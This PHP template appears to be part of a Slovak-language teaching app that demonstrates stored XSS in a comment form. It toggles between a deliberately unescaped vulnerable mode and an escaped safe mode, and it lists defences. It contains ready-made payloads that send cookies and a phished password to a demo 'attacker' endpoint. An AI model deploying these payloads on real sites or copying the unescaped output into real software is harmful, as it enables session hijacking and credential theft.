<?php
/** @var \Framework\Support\LinkGenerator $link */
/** @var string $mode */
/** @var \App\Models\Comment[] $comments */

$title = 'XSS – stored';
$slide = '55';
require __DIR__ . '/../_Partials/header.php';

$stealUrl = $link->url('attacker.steal', [], true);
$payloads = [
    'Alert' => "<script>alert('Stored XSS')</script>",
    'Zmena vzhľadu (defacement)' => '<h1 class="text-danger">Táto stránka bola hacknutá!</h1>',
    'Krádež cookies' => "<script>new Image().src='{$stealUrl}&data='+encodeURIComponent(document.cookie)</script>",
    'Falošné prihlásenie (phishing)' => '<div class="card card-body border-danger">Platnosť prihlásenia vypršala.<input class="form-control my-2" placeholder="Heslo"><button class="btn btn-danger" onclick="new Image().src=\'' . $stealUrl . '&data=heslo:\'+encodeURIComponent(this.previousElementSibling.value);this.textContent=\'OK\'">Prihlásiť</button></div>',
];
?>
<p>
    Útočník vloží JavaScript do komentára, ten sa uloží do DB a <strong>spustí sa každému</strong>, kto si
    stránku zobrazí – aj administrátorovi. Najnebezpečnejší typ XSS, často kombinovaný so
    <a href="<?= $link->url('session.index') ?>">session hijackingom</a>.
    V DB sú uložené rovnaké dáta pre obe verzie – líši sa len výpis.
</p>

<div class="row g-4">
    <div class="col-lg-6">
        <form method="post" class="card card-body mb-3" action="<?= $link->url(['mode' => $mode]) ?>">
            <div class="mb-2">
                <label class="form-label" for="author">Meno</label>
                <input class="form-control" id="author" name="author" value="Útočník" required>
            </div>
            <div class="mb-2">
                <label class="form-label" for="text">Komentár</label>
                <textarea class="form-control font-monospace" id="text" name="text" rows="4" required></textarea>
            </div>
            <div class="small mb-3">Vložiť útok:
                <?php foreach ($payloads as $label => $p) { ?>
                    <a class="payload" href="#" data-payload="<?= e($p) ?>"><?= e($label) ?></a>
                <?php } ?>
            </div>
            <div class="d-flex gap-2">
                <button class="btn btn-primary">Pridať komentár</button>
                <button class="btn btn-outline-secondary" name="clear" value="1" formnovalidate>Zmazať všetky</button>
            </div>
        </form>

        <h3 class="h5">Komentáre (<?= count($comments) ?>)</h3>
        <?php foreach ($comments as $comment) { ?>
            <div class="card mb-2">
                <div class="card-body py-2">
                    <div class="small text-body-secondary">
                        <?php if ($mode === 'vuln') { ?>
                            <strong><?= $comment->getAuthor() ?></strong>
                        <?php } else { ?>
                            <strong><?= e($comment->getAuthor()) ?></strong>
                        <?php } ?>
                        · <?= e($comment->getCreatedAt()) ?>
                    </div>
                    <div>
                        <?php if ($mode === 'vuln') { ?>
                            <?= $comment->getText() /* ZRANITEĽNÉ: bez escapovania */ ?>
                        <?php } else { ?>
                            <?= nl2br(e($comment->getText())) ?>
                        <?php } ?>
                    </div>
                </div>
            </div>
        <?php } ?>
    </div>
    <div class="col-lg-6">
        <?php if ($mode === 'vuln') {
            $codeKind = 'vuln';
            $code = <<<'PHP'
<?php foreach ($comments as $comment) { ?>
    <strong><?= $comment->getAuthor() ?></strong>
    <div><?= $comment->getText() ?></div>
<?php } ?>
PHP;
            require __DIR__ . '/../_Partials/code.php';
            ?>
            <div class="alert alert-warning small">
                Po vložení komentára „Krádež cookies“ sa cookies každého návštevníka odošlú na
                <a href="<?= $link->url('attacker.index') ?>">server útočníka</a>.
            </div>
        <?php } else {
            $codeKind = 'safe';
            $code = <<<'PHP'
<?php foreach ($comments as $comment) { ?>
    <strong><?= e($comment->getAuthor()) ?></strong>
    <div><?= nl2br(e($comment->getText())) ?></div>
<?php } ?>
PHP;
            require __DIR__ . '/../_Partials/code.php';
            ?>
        <?php } ?>
        <div class="alert alert-info small">
            <strong>Ochrana:</strong>
            <ul class="mb-0">
                <li>pri výpise escapovať výstup – <code>htmlspecialchars()</code> / <code>e()</code>
                    (nie mazať značky pri ukladaní do DB),</li>
                <li>ak má používateľ vkladať HTML – sanitizér (napr. HTML Purifier),</li>
                <li><a href="<?= $link->url('csp.index') ?>">Content Security Policy</a> – zakáže inline skripty,</li>
                <li>session cookie s príznakom <code>HttpOnly</code> – JavaScript ju neprečíta.</li>
            </ul>
        </div>
    </div>
</div>
<script>
    document.querySelectorAll('[data-payload]').forEach(a => a.addEventListener('click', ev => {
        ev.preventDefault();
        document.getElementById('text').value = a.dataset.payload;
    }));
</script>
